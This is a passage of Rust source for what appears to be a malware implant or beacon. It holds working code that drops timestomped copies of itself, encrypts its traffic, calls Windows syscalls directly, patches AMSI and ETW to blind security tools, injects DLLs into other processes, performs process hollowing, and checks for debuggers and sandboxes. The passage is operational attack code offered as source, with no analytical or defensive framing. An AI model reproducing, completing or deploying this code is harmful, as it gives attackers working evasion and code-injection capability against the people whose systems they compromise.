    img[bpos + 9..bpos + 11].copy_from_slice(&(ct.len() as u16).to_le_bytes());
    img[bpos + 11..bpos + 11 + ct.len()].copy_from_slice(&ct);
    for b in &mut img[bpos + 11 + ct.len()..bpos + SLOT] {
        *b = 0;
    }

    patch_header(&mut img);
    let pad = rand::random::<u16>() as usize % 2048;
    img.extend((0..pad).map(|_| rand::random::<u8>()));

    let dir = drop_dir();
    fs::create_dir_all(&dir).ok()?;
    let stem = format!(
        "{}_{}",
        cfg().drops[rand::random::<usize>() % cfg().drops.len()],
        rand_str(8)
    );
    let dst = if cfg!(windows) {
        dir.join(format!("{stem}{}", if is_dll() { ".dll" } else { ".exe" })) // [FIX 3]
    } else {
        dir.join(stem)
    };
    fs::write(&dst, &img).ok()?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&dst, fs::Permissions::from_mode(0o755));
    }
    timestomp(&dst);
    Some(dst)
}

// ──────────────────────────────────────────────────────────────── crypto ──

fn session_key(agent: &str) -> [u8; 32] {
    let psk = psk();
    let hk = Hkdf::<Sha256>::new(Some(agent.as_bytes()), &psk);
    let mut k = [0u8; 32];
    hk.expand(b"bcn/v1", &mut k).expect("hkdf length");
    k
}

fn seal(agent: &str, seq: u32, kind: &str, data: &[u8]) -> Option<Vec<u8>> {
    let cipher = XChaCha20Poly1305::new_from_slice(&session_key(agent)).ok()?;
    let mut nonce = [0u8; 24];
    for c in nonce.chunks_mut(8) {
        c.copy_from_slice(&rand::random::<u64>().to_le_bytes());
    }
    let mut pt = Vec::with_capacity(data.len() + kind.len() + 6);
    pt.extend_from_slice(&seq.to_be_bytes());
    pt.extend_from_slice(kind.as_bytes());
    pt.push(0);
    pt.extend_from_slice(data);
    let ct = cipher
        .encrypt(
            XNonce::from_slice(&nonce),
            Payload { msg: &pt, aad: agent.as_bytes() },
        )
        .ok()?;
    let mut out = Vec::with_capacity(ct.len() + 25);
    out.push(VER);
    out.extend_from_slice(&nonce);
    out.extend_from_slice(&ct);
    Some(out)
}

fn open(agent: &str, frame: &[u8]) -> Option<(u32, String, Vec<u8>)> {
    if frame.len() < 26 || frame[0] != VER {
        return None;
    }
    let cipher = XChaCha20Poly1305::new_from_slice(&session_key(agent)).ok()?;
    let pt = cipher
        .decrypt(
            XNonce::from_slice(&frame[1..25]),
            Payload { msg: &frame[25..], aad: agent.as_bytes() },
        )
        .ok()?;
    if pt.len() < 5 {
        return None;
    }
    let seq = u32::from_be_bytes([pt[0], pt[1], pt[2], pt[3]]);
    let rest = &pt[4..];
    let z = rest.iter().position(|&b| b == 0)?;
    Some((
        seq,
        String::from_utf8_lossy(&rest[..z]).into_owned(),
        rest[z + 1..].to_vec(),
    ))
}

// ──────────────────────────────────────────────────────────────── syscalls ──

#[cfg(all(windows, target_arch = "x86_64"))]
mod sc {
    use std::os::raw::c_void;

    core::arch::global_asm!(
        ".global bcn_sc",
        "bcn_sc:",
        "mov r10, rcx",
        "mov eax, dword ptr [rsp + 0x38]",
        "syscall",
        "ret",
    );
    core::arch::global_asm!(
        ".global bcn_sc12",
        "bcn_sc12:",
        "mov r10, rcx",
        "mov eax, dword ptr [rsp + 0x60]",
        "syscall",
        "ret",
    );

    extern "C" {
        pub fn bcn_sc(a1: u64, a2: u64, a3: u64, a4: u64, a5: u64, a6: u64, ssn: u32) -> i32;
        pub fn bcn_sc12(
            a1: u64, a2: u64, a3: u64, a4: u64, a5: u64, a6: u64,
            a7: u64, a8: u64, a9: u64, a10: u64, a11: u64, ssn: u32,
        ) -> i32;
    }

    pub unsafe fn alloc(h: *mut c_void, size: usize) -> Option<*mut c_void> {
        let s = super::ssn(b"NtAllocateVirtualMemory\0")?;
        let mut base: *mut c_void = std::ptr::null_mut();
        let mut sz = size;
        let st = bcn_sc(
            h as u64, &mut base as *mut *mut c_void as u64, 0,
            &mut sz as *mut usize as u64, 0x3000, 0x04, s,
        );
        if st < 0 || base.is_null() { None } else { Some(base) }
    }

    pub unsafe fn alloc_at(h: *mut c_void, base: &mut *mut c_void, size: &mut usize) -> Option<bool> {
        let s = super::ssn(b"NtAllocateVirtualMemory\0")?;
        let st = bcn_sc(
            h as u64, base as *mut *mut c_void as u64, 0,
            size as *mut usize as u64, 0x3000, 0x04, s,
        );
        Some(st >= 0 && !(*base).is_null())
    }

    pub unsafe fn write(h: *mut c_void, dst: *mut c_void, src: &[u8]) -> bool {
        let Some(s) = super::ssn(b"NtWriteVirtualMemory\0") else { return false };
        let mut n = 0usize;
        bcn_sc(h as u64, dst as u64, src.as_ptr() as u64, src.len() as u64,
               &mut n as *mut usize as u64, 0, s) >= 0
    }

    pub unsafe fn protect(h: *mut c_void, addr: *mut c_void, size: usize, new: u32) -> bool {
        let Some(s) = super::ssn(b"NtProtectVirtualMemory\0") else { return false };
        let mut base = addr;
        let mut sz = size;
        let mut old = 0u32;
        bcn_sc(h as u64, &mut base as *mut *mut c_void as u64,
               &mut sz as *mut usize as u64, new,
               &mut old as *mut u32 as u64, 0, s) >= 0
    }

    pub unsafe fn thread(h: *mut c_void, start: *mut c_void, param: *mut c_void) -> bool {
        let Some(s) = super::ssn(b"NtCreateThreadEx\0") else { return false };
        let mut th: *mut c_void = std::ptr::null_mut();
        bcn_sc12(
            &mut th as *mut *mut c_void as u64,
            0x1F_FFFF, 0, h as u64, start as u64, param as u64,
            0, 0, 0, 0, 0, s,
        ) >= 0
            && !th.is_null()
    }
}

#[cfg(all(windows, target_arch = "x86"))]
mod sc {
    use std::os::raw::c_void;

    core::arch::global_asm!(
        ".global bcn_sc",
        "bcn_sc:",
        "push ebp",
        "mov ebp, esp",
        "mov eax, [ebp + 32]",
        "push dword ptr [ebp + 28]",
        "push dword ptr [ebp + 24]",
        "push dword ptr [ebp + 20]",
        "push dword ptr [ebp + 16]",
        "push dword ptr [ebp + 12]",
        "push dword ptr [ebp + 8]",
        "mov edx, 0x7FFE0300",
        "call dword ptr [edx]",
        "leave",
        "ret",
    );
    core::arch::global_asm!(
        ".global bcn_sc12",
        "bcn_sc12:",
        "push ebp",
        "mov ebp, esp",
        "mov eax, [ebp + 52]",
        "push dword ptr [ebp + 48]",
        "push dword ptr [ebp + 44]",
        "push dword ptr [ebp + 40]",
        "push dword ptr [ebp + 36]",
        "push dword ptr [ebp + 32]",
        "push dword ptr [ebp + 28]",
        "push dword ptr [ebp + 24]",
        "push dword ptr [ebp + 20]",
        "push dword ptr [ebp + 16]",
        "push dword ptr [ebp + 12]",
        "push dword ptr [ebp + 8]",
        "mov edx, 0x7FFE0300",
        "call dword ptr [edx]",
        "leave",
        "ret",
    );

    extern "C" {
        pub fn bcn_sc(a1: u64, a2: u64, a3: u64, a4: u64, a5: u64, a6: u64, ssn: u32) -> i32;
        pub fn bcn_sc12(
            a1: u64, a2: u64, a3: u64, a4: u64, a5: u64, a6: u64,
            a7: u64, a8: u64, a9: u64, a10: u64, a11: u64, ssn: u32,
        ) -> i32;
    }

    pub unsafe fn alloc(h: *mut c_void, size: usize) -> Option<*mut c_void> {
        let s = super::ssn(b"NtAllocateVirtualMemory\0")?;
        let mut base: *mut c_void = std::ptr::null_mut();
        let mut sz = size;
        let st = bcn_sc(
            h as u64, &mut base as *mut *mut c_void as u64, 0,
            &mut sz as *mut usize as u64, 0x3000, 0x04, s,
        );
        if st < 0 || base.is_null() { None } else { Some(base) }
    }

    pub unsafe fn alloc_at(h: *mut c_void, base: &mut *mut c_void, size: &mut usize) -> Option<bool> {
        let s = super::ssn(b"NtAllocateVirtualMemory\0")?;
        let st = bcn_sc(
            h as u64, base as *mut *mut c_void as u64, 0,
            size as *mut usize as u64, 0x3000, 0x04, s,
        );
        Some(st >= 0 && !(*base).is_null())
    }

    pub unsafe fn write(h: *mut c_void, dst: *mut c_void, src: &[u8]) -> bool {
        let Some(s) = super::ssn(b"NtWriteVirtualMemory\0") else { return false };
        let mut n = 0usize;
        bcn_sc(h as u64, dst as u64, src.as_ptr() as u64, src.len() as u64,
               &mut n as *mut usize as u64, 0, s) >= 0
    }

    pub unsafe fn protect(h: *mut c_void, addr: *mut c_void, size: usize, new: u32) -> bool {
        let Some(s) = super::ssn(b"NtProtectVirtualMemory\0") else { return false };
        let mut base = addr;
        let mut sz = size;
        let mut old = 0u32;
        bcn_sc(h as u64, &mut base as *mut *mut c_void as u64,
               &mut sz as *mut usize as u64, new,
               &mut old as *mut u32 as u64, 0, s) >= 0
    }

    pub unsafe fn thread(h: *mut c_void, start: *mut c_void, param: *mut c_void) -> bool {
        let Some(s) = super::ssn(b"NtCreateThreadEx\0") else { return false };
        let mut th: *mut c_void = std::ptr::null_mut();
        bcn_sc12(
            &mut th as *mut *mut c_void as u64,
            0x1F_FFFF, 0, h as u64, start as u64, param as u64,
            0, 0, 0, 0, 0, s,
        ) >= 0
            && !th.is_null()
    }
}

#[cfg(windows)]
unsafe fn patch(p: *mut u8, code: &[u8]) {
    let mut old = 0u32;
    if win::VirtualProtect(p.cast(), code.len(), 0x40, &mut old) == 0 {
        return;
    }
    std::ptr::copy_nonoverlapping(code.as_ptr(), p, code.len());
    win::VirtualProtect(p.cast(), code.len(), old, &mut old);
}

#[cfg(windows)]
unsafe fn blind() {
    let amsi = win::LoadLibraryA(b"amsi.dll\0".as_ptr());
    if !amsi.is_null() {
        let hooks: [(&[u8], &[u8]); 2] = [
            (b"AmsiScanBuffer\0", &[0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3]),
            (b"AmsiOpenSession\0", &[0x33, 0xC0, 0xC3]),
        ];
        for (n, code) in hooks {
            if let Some(f) = proc(amsi, n) {
                patch(f, code);
            }
        }
    }
    for dll in [b"ntdll.dll\0".as_slice(), b"advapi32.dll\0".as_slice()] {
        let m = win::GetModuleHandleA(dll.as_ptr());
        for n in [b"EtwEventWrite\0".as_slice(), b"EtwEventWriteFull\0".as_slice()] {
            if let Some(f) = proc(m, n) {
                patch(f, &[0x33, 0xC0, 0xC3]);
            }
        }
    }
}

#[cfg(not(windows))]
unsafe fn blind() {}

// ──────────────────────────────────────────────────────────────── inject ──

#[cfg(windows)]
unsafe fn r_alloc(h: *mut c_void, n: usize) -> Option<*mut c_void> {
    if let Some(p) = sc::alloc(h, n) {
        return Some(p);
    }
    let p = win::VirtualAllocEx(h, std::ptr::null_mut(), n, 0x3000, 0x04);
    if p.is_null() { None } else { Some(p) }
}

#[cfg(windows)]
unsafe fn r_write(h: *mut c_void, dst: *mut c_void, src: &[u8]) -> bool {
    if sc::write(h, dst, src) {
        return true;
    }
    let mut n = 0usize;
    win::WriteProcessMemory(h, dst, src.as_ptr().cast(), src.len(), &mut n) != 0
}

#[cfg(windows)]
unsafe fn r_protect(h: *mut c_void, addr: *mut c_void, size: usize, new: u32) -> bool {
    if sc::protect(h, addr, size, new) {
        return true;
    }
    let mut old = 0u32;
    win::VirtualProtectEx(h, addr, size, new, &mut old) != 0
}

#[cfg(windows)]
unsafe fn r_thread(h: *mut c_void, start: *mut c_void, param: *mut c_void) -> bool {
    if sc::thread(h, start, param) {
        return true;
    }
    !win::CreateRemoteThread(
        h, std::ptr::null_mut(), 0, start, param, 0, std::ptr::null_mut(),
    )
    .is_null()
}

#[cfg(all(windows, target_arch = "x86_64"))]
fn stub(addr: usize) -> Vec<u8> {
    let mut s = vec![0x48, 0x83, 0xEC, 0x28, 0x48, 0xB8];
    s.extend_from_slice(&(addr as u64).to_le_bytes());
    s.extend_from_slice(&[0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x28, 0xC3]);
    s
}

#[cfg(all(windows, target_arch = "x86"))]
fn stub(addr: usize) -> Vec<u8> {
    let mut s = vec![0x68];
    s.extend_from_slice(&(addr as u32).to_le_bytes());
    s.extend_from_slice(&[0xB8]);
    s.extend_from_slice(&(addr as u32).to_le_bytes());
    s.extend_from_slice(&[0xFF, 0xD0, 0xC3]);
    s
}

#[cfg(windows)]
fn inject(pid: u32, dll: &Path) -> bool {
    if !dll.is_file() {
        return false;
    }
    let Ok(path) = fs::canonicalize(dll) else { return false };
    let mut name = path.to_string_lossy().as_bytes().to_vec();
    name.push(0);

    let addr = unsafe {
        win::GetProcAddress(
            win::GetModuleHandleA(b"kernel32.dll\0".as_ptr()),
            b"LoadLibraryA\0".as_ptr(),
        ) as usize
    };
    if addr == 0 {
        return false;
    }
    let code = stub(addr);

    unsafe {
        let h = win::OpenProcess(0x1F0FFF, 0, pid);
        if h.is_null() {
            return false;
        }
        let Some(rname) = r_alloc(h, name.len()) else { return false };
        if !r_write(h, rname, &name) {
            return false;
        }
        let Some(rsc) = r_alloc(h, code.len()) else { return false };
        if !r_write(h, rsc, &code) || !r_protect(h, rsc, code.len(), 0x20) {
            return false;
        }
        r_thread(h, rsc, rname)
    }
}

#[cfg(not(windows))]
fn inject(_pid: u32, _dll: &Path) -> bool {
    false
}

// ────────────────────────────────────────────────────────── hollowing ──

#[cfg(windows)]
#[repr(C)]
struct Pbi {
    exit: usize,
    peb: usize,
    affinity: usize,
    prio: isize,
    pid: usize,
    ppid: usize,
}

#[cfg(windows)]
fn wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(Some(0)).collect()
}

#[cfg(windows)]
fn rd_u16(p: &[u8], off: usize) -> Option<u16> {
    p.get(off..off + 2).map(|s| u16::from_le_bytes([s[0], s[1]]))
}

#[cfg(windows)]
fn rd_u32(p: &[u8], off: usize) -> Option<u32> {
    p.get(off..off + 4)
        .map(|s| u32::from_le_bytes([s[0], s[1], s[2], s[3]]))
}

#[cfg(windows)]
fn rd_u64(p: &[u8], off: usize) -> Option<u64> {
    p.get(off..off + 8).map(|s| {
        u64::from_le_bytes([s[0], s[1], s[2], s[3], s[4], s[5], s[6], s[7]])
    })
}

// [FIX 4] file-buffer export lookup so a hollowed dll starts at Run, not DllMain
#[cfg(windows)]
fn rva2off(img: &[u8], nsec: usize, sect: usize, rva: usize) -> Option<usize> {
    for i in 0..nsec {
        let sh = sect + i * 40;
        let va = rd_u32(img, sh + 12)? as usize;
        let vs = rd_u32(img, sh + 8)? as usize;
        let raw = rd_u32(img, sh + 16)? as usize;
        let ptr = rd_u32(img, sh + 20)? as usize;
        if rva >= va && rva < va + vs.max(raw) {
            let off = ptr.checked_add(rva - va)?;
            if off < img.len() {
                return Some(off);
            }
        }
    }
    None
}

#[cfg(windows)]
fn export_entry(
    img: &[u8], opt: usize, nsec: usize, sect: usize, name: &[u8],
) -> Option<usize> {
    let rva = rd_u32(img, opt + cx::DD_OFF).ok()? as usize;
    if rva == 0 {
        return None;
    }
    let dir = rva2off(img, nsec, sect, rva)?;
    let n_names = rd_u32(img, dir + 0x18).ok()? as usize;
    if n_names == 0 || n_names > 4096 {
        return None;
    }
    let names = rva2off(img, nsec, sect, rd_u32(img, dir + 0x20).ok()? as usize)?;
    let ords = rva2off(img, nsec, sect, rd_u32(img, dir + 0x24).ok()? as usize)?;
    let funcs = rva2off(img, nsec, sect, rd_u32(img, dir + 0x1C).ok()? as usize)?;
    for i in 0..n_names {
        let np = rva2off(img, nsec, sect, rd_u32(img, names + i * 4).ok()? as usize)?;
        let end = img[np..].iter().position(|&b| b == 0)?;
        if &img[np..np + end] != name {
            continue;
        }
        let ord = rd_u16(img, ords + i * 2).ok()? as usize;
        return rd_u32(img, funcs + ord * 4).ok().map(|v| v as usize);
    }
    None
}

#[cfg(windows)]
fn prot_of(ch: u32) -> u32 {
    let x = ch & 0x2000_0000 != 0;
    let w = ch & 0x8000_0000 != 0;
    let r = ch & 0x4000_0000 != 0;
    match (x, w, r) {
        (true, true, _) => 0x40,
        (true, false, true) => 0x20,
        (true, false, false) => 0x10,
        (false, true, _) => 0x04,
        (false, false, true) => 0x02,
        _ => 0x01,
    }
}

#[cfg(windows)]
unsafe fn relocs(
    h: *mut c_void,
    base: *mut c_void,
    img: &[u8],
    opt: usize,
    delta: isize,
) -> Result<(), String> {
    if delta == 0 {
        return Ok(());
    }
    let magic = rd_u16(img, opt).ok_or("bad magic")?;
    let n_rva = rd_u32(img, opt + cx::NRVA_OFF).ok_or("bad n_rva")?;
    if n_rva < 6 {
        return Err("no relocation directory".into());
    }
    let dd = opt + cx::DD_OFF;
    let rva = rd_u32(img, dd + cx::RELOC_DD).ok_or("bad reloc rva")? as usize;
    let size = rd_u32(img, dd + cx::RELOC_DD + 4).ok_or("bad reloc size")? as usize;
    if rva == 0 || size == 0 {
        return Err("empty relocation table".into());
    }
    let end = (rva + size).min(img.len());
    let mut p = rva;
    let mut n = 0usize;
    let mut w = 0usize;
    while p + 8 <= end {
        let page = rd_u32(img, p).ok_or("bad reloc page")? as usize;
        let blk = rd_u32(img, p + 4).ok_or("bad reloc block")? as usize;
        if blk < 8 || p + blk > end {
            break;
        }
        let mut e = p + 8;
        while e + 2 <= p + blk {
            let ent = u16::from_le_bytes([img[e], img[e + 1]]);
            let ty = ent >> 12;
            let off = (ent & 0x0FFF) as usize;
            let at = base.add(page + off);
            match ty {
                3 => {
                    let mut v = 0u32;
                    win::ReadProcessMemory(h, at.cast(), &mut v as *mut u32 as *mut c_void, 4, &mut n);
                    v = (v as isize).wrapping_add(delta) as u32;
                    win::WriteProcessMemory(h, at, &v as *const u32 as *const c_void, 4, &mut w);
                }
                10 => {
                    let mut v = 0u64;
                    win::ReadProcessMemory(h, at.cast(), &mut v as *mut u64 as *mut c_void, 8, &mut n);
                    v = (v as isize).wrapping_add(delta) as u64;
                    win::WriteProcessMemory(h, at, &v as *const u64 as *const c_void, 8, &mut w);
                }
                _ => {}
            }
            e += 2;
        }
        p += blk;
    }
    Ok(())
}

#[cfg(windows)]
fn hollow(target: &str) -> Result<String, String> {
    let img = fs::read(self_path()).map_err(|e| e.to_string())?;
    if img.len() < 0x200 || img[0] != b'M' || img[1] != b'Z' {
        return Err("not a PE".into());
    }
    let pe = rd_u32(&img, 0x3C).ok_or("bad e_lfanew")? as usize;
    if rd_u32(&img, pe) != Some(0x0000_4550) {
        return Err("bad PE sig".into());
    }
    let machine = rd_u16(&img, pe + 4).ok_or("bad machine")?;

    #[cfg(target_arch = "x86_64")]
    {
        if machine != 0x8664 {
            return Err("not an x64 image".into());
        }
    }
    #[cfg(target_arch = "x86")]
    {
        if machine != 0x014C {
            return Err("not an x86 image".into());
        }
    }

    let nsec = rd_u16(&img, pe + 6).ok_or("bad nsec")? as usize;
    let optsz = rd_u16(&img, pe + 0x14).ok_or("bad optsz")? as usize;
    let opt = pe + 0x18;
    let is_dll = rd_u16(&img, opt + 0x16).ok_or("bad characteristics")? & 0x2000 != 0; // [FIX 4]
    let size_img = rd_u32(&img, opt + 0x38).ok_or("bad image size")? as usize;
    let size_hdr = rd_u32(&img, opt + 0x3C).ok_or("bad header size")? as usize;
    let sect = opt + optsz;
    if nsec == 0 || nsec > 96 || size_img == 0 || size_img > 0x1000_0000 {
        return Err("sanity check failed".into());
    }
    if sect + nsec * 40 > img.len() {
        return Err("truncated section table".into());
    }
    let entry = if is_dll {
        export_entry(&img, opt, nsec, sect, b"Run").ok_or("no Run export in dll")?
    } else {
        rd_u32(&img, opt + 0x10).ok_or("bad entry")? as usize
    };
    if entry == 0 || entry >= size_img {
        return Err("bad entry point".into());
    }

    #[cfg(target_arch = "x86_64")]
    let base_pref = rd_u64(&img, opt + cx::IMAGE_BASE).ok_or("bad base")? as usize;
    #[cfg(target_arch = "x86")]
    let base_pref = rd_u32(&img, opt + cx::IMAGE_BASE).ok_or("bad base")? as usize;

    let mut cmd = wide(&format!("\"{}\" {}", self_path().display(), cfg().marker));
    let app = wide(target);
    let mut si = vec![0u8; cx::SI];
    si[0..4].copy_from_slice(&(cx::SI as u32).to_le_bytes());
    let mut pi = win::ProcInfo {
        process: std::ptr::null_mut(),
        thread: std::ptr::null_mut(),
        pid: 0,
        tid: 0,
    };

    let ok = unsafe {
        win::CreateProcessW(
            app.as_ptr(),
            cmd.as_mut_ptr(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            0,
            0x0000_0004 | CREATE_NO_WINDOW,
            std::ptr::null_mut(),
            std::ptr::null(),
            si.as_mut_ptr().cast(),
            &mut pi,
        )
    };
    if ok == 0 {
        return Err("CreateProcessW failed".into());
    }

    let r = unsafe {
        hollow_into(&img, &pi, opt, sect, nsec, entry, base_pref, size_img, size_hdr, &cmd)
    };
    if r.is_err() {
        win::CloseHandle(pi.thread);
        win::CloseHandle(pi.process);
    }
    r.map(|_| format!("hollowed {} (pid {})", target, pi.pid))
}

#[cfg(windows)]
#[allow(clippy::too_many_arguments)]
unsafe fn hollow_into(
    img: &[u8],
    pi: &win::ProcInfo,
    opt: usize,
    sect: usize,
    nsec: usize,
    entry: usize,
    base_pref: usize,
    size_img: usize,
    size_hdr: usize,
    cmd: &[u16],
) -> Result<(), String> {
    let h = pi.process;

    let mut pbi: Pbi = std::mem::zeroed();
    let mut ret = 0u32;
    let st = win::NtQueryInformationProcess(
        h, 0, &mut pbi as *mut Pbi as *mut c_void,
        std::mem::size_of::<Pbi>() as u32, &mut ret,
    );
    if st < 0 || pbi.peb == 0 {
        return Err("NtQueryInformationProcess failed".into());
    }
    let peb = pbi.peb as *mut u8;

    let mut old_base = 0usize;
    let mut n = 0usize;
    win::ReadProcessMemory(
        h, peb.add(PEB_IMG_OFF) as *const c_void,
        &mut old_base as *mut usize as *mut c_void,
        std::mem::size_of::<usize>(), &mut n,
    );
    if old_base != 0 {
        win::NtUnmapViewOfSection(h, old_base as *mut c_void);
    }

    let mut base = base_pref as *mut c_void;
    let mut want = size_img;
    let allocd = sc::alloc_at(h, &mut base, &mut want).unwrap_or(false);
    if !allocd {
        base = win::VirtualAllocEx(h, base_pref as *mut c_void, size_img, 0x3000, 0x04);
        if base.is_null() {
            base = win::VirtualAllocEx(h, std::ptr::null_mut(), size_img, 0x3000, 0x04);
        }
        if base.is_null() {
            return Err("allocation failed".into());
        }
    }

    let hdr = size_hdr.min(img.len());
    let mut w = 0usize;
    if win::WriteProcessMemory(h, base, img.as_ptr().cast(), hdr, &mut w) == 0 {
        return Err("header write failed".into());
    }

    let mut written: Vec<(*mut c_void, usize, u32)> = Vec::with_capacity(nsec);
    for i in 0..nsec {
        let sh = sect + i * 40;
        let vsize = rd_u32(img, sh + 8).ok_or("bad vsize")? as usize;
        let va = rd_u32(img, sh + 12).ok_or("bad va")? as usize;
        let raw = rd_u32(img, sh + 16).ok_or("bad raw")? as usize;
        let ptr = rd_u32(img, sh + 20).ok_or("bad ptr")? as usize;
        let ch = rd_u32(img, sh + 36).ok_or("bad ch")?;
        if va == 0 {
            continue;
        }
        if raw != 0 && vsize != 0 {
            let end = (ptr + raw).min(img.len());
            if ptr < end {
                let dst = base.add(va);
                if win::WriteProcessMemory(
                    h, dst, img[ptr..end].as_ptr().cast(), end - ptr, &mut w,
                ) == 0
                {
                    return Err("section write failed".into());
                }
                if vsize > raw {
                    let pad = vec![0u8; vsize - raw];
                    win::WriteProcessMemory(h, dst.add(raw), pad.as_ptr().cast(), pad.len(), &mut w);
                }
            }
        }
        written.push((base.add(va), vsize.max(raw), ch));
    }

    let delta = base as isize - base_pref as isize;
    relocs(h, base, img, opt, delta)?;

    for (at, size, ch) in written {
        let mut old = 0u32;
        win::VirtualProtectEx(h, at, size, prot_of(ch), &mut old);
    }

    win::WriteProcessMemory(
        h, peb.add(PEB_IMG_OFF) as *mut c_void,
        &base as *const *mut c_void as *const c_void,
        std::mem::size_of::<usize>(), &mut w,
    );

    let pp = {
        let mut v = 0usize;
        win::ReadProcessMemory(
            h, peb.add(PEB_PP_OFF) as *const c_void,
            &mut v as *mut usize as *mut c_void,
            std::mem::size_of::<usize>(), &mut n,
        );
        v as *mut u8
    };
    if !pp.is_null() {
        let need = cmd.len() * 2;
        let mut rbuf = win::VirtualAllocEx(h, std::ptr::null_mut(), need, 0x3000, 0x04);
        if rbuf.is_null() && size_img > 0x1000 {
            rbuf = base.add(size_img - 0x1000);
        }
        if !rbuf.is_null()
            && need <= 0x1000
            && win::WriteProcessMemory(h, rbuf, cmd.as_ptr().cast(), need, &mut w) != 0
        {
            let len = ((cmd.len() - 1) * 2) as u16;
            let max = need as u16;
            win::WriteProcessMemory(h, pp.add(cx::CMD_LEN), &len as *const u16 as *const c_void, 2, &mut w);
            win::WriteProcessMemory(h, pp.add(cx::CMD_MAX), &max as *const u16 as *const c_void, 2, &mut w);
            win::WriteProcessMemory(
                h, pp.add(cx::CMD_BUF),
                &rbuf as *const *mut c_void as *const c_void,
                std::mem::size_of::<usize>(), &mut w,
            );
        }
    }

    let mut ctx = vec![0u8; cx::SIZE];
    ctx[cx::FLAGS..cx::FLAGS + 4].copy_from_slice(&cx::FLAGS_FULL.to_le_bytes());
    if win::GetThreadContext(pi.thread, ctx.as_mut_ptr()) == 0 {
        return Err("GetThreadContext failed".into());
    }
    let rip = base as usize + entry;
    #[cfg(target_arch = "x86_64")]
    ctx[cx::RIP..cx::RIP + 8].copy_from_slice(&(rip as u64).to_le_bytes());
    #[cfg(target_arch = "x86")]
    ctx[cx::RIP..cx::RIP + 4].copy_from_slice(&(rip as u32).to_le_bytes());
    if win::SetThreadContext(pi.thread, ctx.as_ptr()) == 0 {
        return Err("SetThreadContext failed".into());
    }
    if win::ResumeThread(pi.thread) == u32::MAX {
        return Err("ResumeThread failed".into());
    }
    win::CloseHandle(pi.thread);
    win::CloseHandle(pi.process);
    Ok(())
}

// ──────────────────────────────────────────────────────────────── triage ──

#[cfg(windows)]
fn is_admin() -> bool {
    unsafe {
        let mut tok: *mut c_void = std::ptr::null_mut();
        if win::OpenProcessToken(win::GetCurrentProcess(), 0x0008, &mut tok) == 0 {
            return false;
        }
        let mut elev = 0u32;
        let mut ret = 0u32;
        let ok = win::GetTokenInformation(
            tok, 20, &mut elev as *mut u32 as *mut c_void, 4, &mut ret,
        ) != 0;
        win::CloseHandle(tok);
        ok && elev != 0
    }
}

#[cfg(not(windows))]
fn is_admin() -> bool {
    fs::read_to_string("/proc/self/status")
        .ok()
        .and_then(|s| {
            s.lines()
                .find(|l| l.starts_with("Uid:"))
                .map(|l| l.split_whitespace().nth(1) == Some("0"))
        })
        .unwrap_or(false)
}

#[cfg(windows)]
unsafe fn rdtsc() -> u64 {
    #[cfg(target_arch = "x86_64")]
    {
        core::arch::x86_64::_rdtsc()
    }
    #[cfg(target_arch = "x86")]
    {
        core::arch::x86::_rdtsc()
    }
}

#[cfg(windows)]
fn dbg() -> bool {
    unsafe {
        let peb = peb();
        if !peb.is_null() {
            if *peb.add(0x02) != 0 {
                return true;
            }
            let gf = *(peb.add(NTGLOBAL_OFF) as *const u32);
            if gf & 0x70 == 0x70 {
                return true;
            }
        }
        let me = win::GetCurrentProcess();
        let mut remote = 0i32;
        if let Some(f) = api().and_then(|a| a.CheckRemoteDebuggerPresent) {
            if f(me, &mut remote) != 0 && remote != 0 {
                return true;
            }
        }
        if win::CloseHandle(me) != 0 {
            return true;
        }
        let mut ctx = vec![0u8; cx::SIZE];
        ctx[cx::FLAGS..cx::FLAGS + 4].copy_from_slice(&cx::FLAGS_FULL.to_le_bytes());
        if win::GetThreadContext(win::GetCurrentThread(), ctx.as_mut_ptr()) != 0 {
            for off in cx::DR {
                #[cfg(target_arch = "x86_64")]
                let hit = u64::from_le_bytes(ctx[off..off + 8].try_into().unwrap()) != 0;
                #[cfg(target_arch = "x86")]
                let hit = u32::from_le_bytes(ctx[off..off + 4].try_into().unwrap()) != 0;
                if hit {
                    return true;
                }
            }
        }
        let a = rdtsc();
        thread::sleep(Duration::from_millis(10));
        if rdtsc().wrapping_sub(a) < 8_000_000 {
            return true;
        }
    }
    false
}

#[cfg(not(windows))]
fn dbg() -> bool {
    false
}

#[cfg(windows)]
fn sandbox() -> bool {
    unsafe {
        if dbg() || win::IsDebuggerPresent() != 0 {
            return true;
        }
        let up = win::GetTickCount64();
        if up != 0 && up < 600_000 {
            return true;
        }
        let mut ms: win::MemStatus = std::mem::zeroed();
        ms.len = std::mem::size_of::<win::MemStatus>() as u32;
        if win::GlobalMemoryStatusEx(&mut ms) != 0 && ms.total < 2 << 30 {
            return true;
        }
        let mut free = 0u64;
        let mut total = 0u64;
        let c: Vec<u16> = "C:\\".encode_utf16().chain(Some(0)).collect();
        if win::GetDiskFreeSpaceExW(c.as_ptr(), &mut free, &mut total, std::ptr::null_mut()) != 0
            && total < 60 << 30
        {
            return true;
        }
        for d in [
            b"SbieDll.dll\0".as_slice(),
            b"cmdvrt32.dll\0",
            b"snxhk.dll\0",
            b"wdbp.dll\0",
            b"vboxhook.dll\0",
        ] {
            if !win::GetModuleHandleA(d.as_ptr()).is_null() {
                return true;
            }
        }
        if env::var("USERNAME")
            .map(|u| {
                u.eq_ignore_ascii_case("sandbox") || u.eq_ignore_ascii_case("wdagutilityaccount")
            })
            .unwrap_or(false)
        {
            return true;
        }
        let a = win::GetTickCount64();
        thread::sleep(Duration::from_secs(3));
        let b = win::GetTickCount64();
        if a != 0 && b.wrapping_sub(a) < 2_500 {
            return true;
        }
    }
    false
}

#[cfg(not(windows))]
fn sandbox() -> bool {
    let cpu = fs::read_to_string("/proc/cpuinfo").unwrap_or_default();
    if cpu.contains("QEMU Virtual CPU") || cpu.contains("KVM") {
        return true;
    }
    if cpu.matches("processor").count() < 2 {
        return true;
    }
    false
}

#[cfg(windows)]
fn sleep_j(ms: u64) {
    let lo = ms.saturating_sub(ms / 4);
    let hi = ms + ms / 4;
    let want = jitter(lo, hi);
    let a = unsafe { rdtsc() };
    thread::sleep(Duration::from_millis(want));
    if unsafe { rdtsc() }.wrapping_sub(a) < ms.saturating_mul(800) {
        thread::sleep(Duration::from_millis(ms / 2));
    }
}

#[cfg(not(windows))]
fn sleep_j(ms: u64) {
    let lo = ms.saturating_sub(ms / 4);
